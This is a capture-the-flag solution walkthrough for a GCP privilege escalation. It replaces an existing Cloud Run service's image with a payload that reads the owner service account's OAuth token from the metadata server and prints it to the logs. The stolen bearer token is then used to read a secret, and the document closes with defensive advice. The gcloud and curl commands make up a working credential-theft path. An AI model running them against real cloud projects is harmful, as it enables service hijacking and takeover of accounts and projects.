# Solution: Cloud Run Image Update with actAs to Admin

A step-by-step walkthrough of the `gcp-cloudrunserviceimages-002` privilege escalation path. You start as `pl-prod-cri002-start` and finish by reading a CTF flag only `roles/owner` can access.

## The Challenge

You have credentials for the `pl-prod-cri002-start` service account. It holds no project-level roles of its own. Somewhere in the project there is an existing Cloud Run service running as a far more privileged identity. You cannot create new services, but you have been granted the ability to *update* one — and to act as the identity it runs as. That is enough.

Two custom roles make this possible:
- a minimal role granting only `iam.serviceAccounts.actAs`, bound on the privileged `pl-prod-cri002-target` service account; and
- a project-level role granting `run.services.update` + `run.operations.get`.

Cloud Run re-checks `iam.serviceAccounts.actAs` on a service's *current* runtime service account for **any** update — even one that only changes the container image. So those two grants together let you replace a victim service's image with your own code, running as the target.

## Reconnaissance

Confirm who you are and that you cannot read the flag directly:

```bash
gcloud auth print-access-token --impersonate-service-account=pl-prod-cri002-start@<project_id>.iam.gserviceaccount.com
# tokeninfo shows email: pl-prod-cri002-start@<project_id>.iam.gserviceaccount.com

gcloud secrets versions access latest --secret=pl-gcp-cloudrunserviceimages-002-flag \
  --impersonate-service-account=pl-prod-cri002-start@<project_id>.iam.gserviceaccount.com
# ERROR: PERMISSION_DENIED on secretmanager.versions.access
```

Enumerate Cloud Run services and find the victim running as a privileged SA:

```bash
gcloud run services list --format='table(metadata.name, spec.template.spec.serviceAccountName)' \
  --impersonate-service-account=pl-prod-cri002-start@<project_id>.iam.gserviceaccount.com
# pl-cri002-victim-<suffix>  pl-prod-cri002-target@<project_id>.iam.gserviceaccount.com
```

The victim runs as `pl-prod-cri002-target`, which holds `roles/owner`.

## Exploitation

Update (hijack) the victim service, swapping its benign image for a public Docker Hub image running an inline payload. The payload reads the attached identity's OAuth token from the metadata server and prints it (flushed) to stdout → Cloud Run logs:

```bash
# Python payload: fetch target_sa's token/email from the metadata server at
# startup and on every GET, print them flushed, then serve HTTP so the new
# revision passes Cloud Run's startup probe.
gcloud run services update pl-cri002-victim-<suffix> \
  --image=docker.io/library/python:3.13-slim \
  --region=<region> --project=<project_id> \
  --command=python --args=-c \
  --args='import os;exec(os.environ["EXFIL_PAYLOAD"])' \
  --env-vars-file=payload.yaml \
  --impersonate-service-account=pl-prod-cri002-start@<project_id>.iam.gserviceaccount.com
```

`run.services.update` authorizes the image swap; `iam.serviceAccounts.actAs` on `pl-prod-cri002-target` is re-checked even though you are not changing the service account field. The new revision boots and the startup payload exfiltrates the token:

```bash
gcloud logging read \
  'resource.type=cloud_run_revision AND resource.labels.service_name=pl-cri002-victim-<suffix>' \
  --project=<project_id> --limit=20 --format='value(textPayload)' \
  --impersonate-service-account=pl-prod-cri002-start@<project_id>.iam.gserviceaccount.com
# EXFIL_EMAIL: pl-prod-cri002-target@<project_id>.iam.gserviceaccount.com
# EXFIL_TOKEN: {"access_token":"ya29.<token>","expires_in":3599,...}
```

## Verification

The exfiltrated token is a raw bearer token for the target service account — use it directly, not via gcloud impersonation:

```bash
curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=$EXFILTRATED_TOKEN"
# "email": "pl-prod-cri002-target@<project_id>.iam.gserviceaccount.com"
```

## Capture the Flag

`roles/owner` includes `secretmanager.versions.access`, so the bearer token alone reads the flag:

```bash
curl -s -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  "https://secretmanager.googleapis.com/v1/projects/<project_id>/secrets/pl-gcp-cloudrunserviceimages-002-flag/versions/latest:access" \
  | jq -r '.payload.data' | base64 -d
```

## What Happened

You turned `run.services.update` on an existing service plus `iam.serviceAccounts.actAs` on that service's runtime identity into full project ownership. Unlike the create variant (`gcp-cloudrunserviceimages-001`), you created nothing — you hijacked a service that was already running as a privileged account. The key fact: **Cloud Run enforces actAs on a service's current runtime SA for every update, including an image-only change**, so controlling the image is equivalent to controlling the identity. No Artifact Registry access was needed because the public Docker Hub image is pulled server-side by Cloud Run. The defense is to never grant `run.services.update` and `actAs`-on-its-runtime-SA to the same principal, and to keep Cloud Run runtime identities least-privileged.
